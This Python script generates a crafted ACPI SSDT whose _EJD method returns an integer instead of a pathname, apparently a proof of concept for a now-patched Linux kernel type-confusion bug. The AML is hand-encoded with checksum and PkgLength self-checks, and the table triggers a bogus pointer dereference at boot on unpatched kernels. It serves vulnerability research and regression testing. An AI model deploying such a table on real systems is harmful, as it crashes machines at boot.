#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Vaibhav (kproof)
r"""Generate the crafted SSDT used by the ACPI _EJD type-confusion proof.

The AML below is the hand-encoded equivalent of this ASL (the same
recipe as in findings8/acpi-hunt.md SS1):

    DefinitionBlock ("ejd-ssdt.aml", "SSDT", 2, "KPROOF", "EJDSSDT", 1)
    {
        Scope (\_SB)
        {
            Device (DEV0)
            {
                Name (_HID, "INT0001")
                Method (_EJD, 0) { Return (0x4141414141414141) }
            }
        }
    }

_EJD is specified to return a pathname string, but here it returns
an Integer. acpi_bus_get_ejd() (drivers/acpi/scan.c) used to pass
obj->string.pointer -- which aliases integer.value in union
acpi_object -- straight to acpi_get_handle() as a pathname, so the
constant 0x4141414141414141 became a bogus pointer dereferenced at
pathname[0] during boot-time ACPI scan. The patched kernel checks
obj->type == ACPI_TYPE_STRING first and simply ignores the bogus
_EJD, so the same table boots cleanly with DEV0 present.

Encoding notes (ACPI AML, see ACPICA psargs.c
acpi_ps_get_next_package_length for the PkgLength semantics
mirrored by the self-check below):

- ScopeOp 0x10, DeviceOp 0x5B 0x82, NameOp 0x08, MethodOp 0x14,
  ReturnOp 0xA0, StringOp 0x0D, QWordConstOp 0x0E.
- PkgLength is measured from the first PkgLength byte to the end
  of the package (it includes its own bytes). All packages here
  fit the single-byte form (< 64), so PkgLength is one byte.
- \_SB is RootChar (0x5C) followed by the NameSeg "_SB_".
- MethodFlags byte 0x00: zero arguments, not serialized.
- No _STA: a missing _STA defaults to present|enabled|UI|
  functioning in acpi_bus_get_status_handle() (drivers/acpi/bus.c),
  and _EJD is evaluated in acpi_bus_attach() before the readiness
  gate anyway, so the hunt recipe (_HID + _EJD only) is enough.

The SSDT header (36 bytes) is fully deterministic (fixed OEM ids
and revisions, no timestamps), so reruns are byte-identical. The
generator self-checks: header length field == file size, the
byte-9 checksum makes the whole table sum to 0 mod 256, and the
three PkgLengths (Scope/Device/Method) decode to exactly the
constructed package boundaries.

Usage: make_acpi_ssdt.py [output.aml]   (default: ejd-ssdt.aml)
"""

import argparse
import struct
import sys

EJD_VALUE = 0x4141414141414141
HID = b"INT0001"


def pkglen(payload_len):
    """ACPI PkgLength for a package whose payload (bytes after the
    PkgLength field) is payload_len bytes, using the minimal
    encoding. The returned value counts from the first PkgLength
    byte, i.e. it includes the PkgLength bytes themselves."""
    for field_size, max_value in (
        (1, 0x3F),
        (2, 0xFFF),
        (3, 0xFFFFF),
        (4, 0xFFFFFFF),
    ):
        total = payload_len + field_size
        if total <= max_value:
            out = bytearray()
            out.append(((field_size - 1) << 6) | (total & 0x0F if field_size > 1 else total))
            shift = 4
            remaining = total >> 4 if field_size > 1 else 0
            while shift < 8 * field_size - 4 and field_size > 1:
                out.append(remaining & 0xFF)
                remaining >>= 8
                shift += 8
            return bytes(out)
    raise ValueError(f"package payload too large: {payload_len} bytes")


def package(op_tuple, payload):
    return bytes(op_tuple) + pkglen(len(payload)) + payload


def decode_pkglen(data, offset):
    """Decode a PkgLength at offset; return (value, field_size)."""
    first = data[offset]
    extra = first >> 6
    value = first & (0x0F if extra else 0x3F)
    for i in range(1, extra + 1):
        value |= data[offset + i] << (4 + 8 * (i - 1))
    return value, extra + 1


def build_aml():
    # Method (_EJD, 0) { Return (0x4141414141414141) }
    method_payload = (
        b"_EJD"
        + bytes([0x00])  # MethodFlags: 0 args, not serialized
        + bytes([0xA0, 0x0E])  # ReturnOp, QWordConstOp
        + struct.pack("<Q", EJD_VALUE)
    )
    method = package((0x14,), method_payload)  # MethodOp

    # Name (_HID, "INT0001")
    name = bytes([0x08]) + b"_HID" + bytes([0x0D]) + HID + b"\x00"

    # Device (DEV0) { Name (_HID, "INT0001") Method (_EJD, 0) {...} }
    device = package((0x5B, 0x82), b"DEV0" + name + method)

    # Scope (\_SB) { Device (DEV0) {...} }
    scope = package((0x10,), b"\x5c_SB_" + device)
    return scope, device, method


def build_ssdt():
    body, device, method = build_aml()
    header_len = 36
    total_len = header_len + len(body)

    header = bytearray()
    header += b"SSDT"  # Signature
    header += struct.pack("<I", total_len)  # Length
    header += bytes([2])  # Revision
    header += bytes([0])  # Checksum (patched below)
    header += b"KPROOF"  # OEMID (6-byte field)
    header += b"EJDSSDT" + b" "  # OEM Table ID (8-byte field, space padded)
    header += struct.pack("<I", 1)  # OEM Revision
    header += b"KPRF"  # Creator ID
    header += struct.pack("<I", 1)  # Creator Revision
    assert len(header) == header_len, len(header)

    table = bytes(header) + body
    checksum = (-sum(table)) & 0xFF
    table = table[:9] + bytes([checksum]) + table[10:]
    return table, body, device, method


def self_check(table, body, device, method):
    errors = []
    if table[0:4] != b"SSDT":
        errors.append("signature is not SSDT")
    (length,) = struct.unpack_from("<I", table, 4)
    if length != len(table):
        errors.append(f"header Length {length} != file size {len(table)}")
    if sum(table) % 256 != 0:
        errors.append("checksum does not make the table sum to 0 mod 256")
    if table[8] != 2:
        errors.append(f"header Revision is {table[8]}, expected 2")
    for marker in (b"_HID", HID, b"_EJD", struct.pack("<Q", EJD_VALUE)):
        if marker not in body:
            errors.append(f"AML body is missing marker {marker!r}")

    # Re-decode the three PkgLengths and check the boundaries.
    # Scope: opcode at body[0], PkgLength at body[1].
    scope_len, scope_field = decode_pkglen(body, 1)
    if 1 + scope_len != len(body):
        errors.append(
            f"Scope PkgLength ends at body+{1 + scope_len}, body is {len(body)} bytes"
        )
    # Device: starts right after ScopeOp + PkgLength + \_SB name.
    dev_off = 1 + scope_field + len(b"\x5c_SB_")
    if body[dev_off:dev_off + 2] != b"\x5b\x82":
        errors.append("DeviceOp not at the expected offset in the Scope")
    dev_len, dev_field = decode_pkglen(body, dev_off + 2)
    if dev_off + 2 + dev_len != dev_off + len(device):
        errors.append("Device PkgLength does not match the constructed device")
    # Method: last term of the device.
    meth_off = len(body) - len(method)
    if body[meth_off] != 0x14:
        errors.append("MethodOp not at the expected offset in the Device")
    meth_len, _meth_field = decode_pkglen(body, meth_off + 1)
    if meth_off + 1 + meth_len != meth_off + len(method):
        errors.append("Method PkgLength does not match the constructed method")
    return errors


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument(
        "output",
        nargs="?",
        default="ejd-ssdt.aml",
        help="output AML file (default: ejd-ssdt.aml)",
    )
    args = parser.parse_args(argv)

    table, body, device, method = build_ssdt()
    errors = self_check(table, body, device, method)
    if errors:
        for err in errors:
            print(f"make_acpi_ssdt: self-check failed: {err}", file=sys.stderr)
        return 1

    with open(args.output, "wb") as f:
        f.write(table)
    print(
        f"make_acpi_ssdt: wrote {args.output} ({len(table)} bytes, "
        f"SSDT rev 2, checksum ok, _EJD returns 0x{EJD_VALUE:016x})"
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
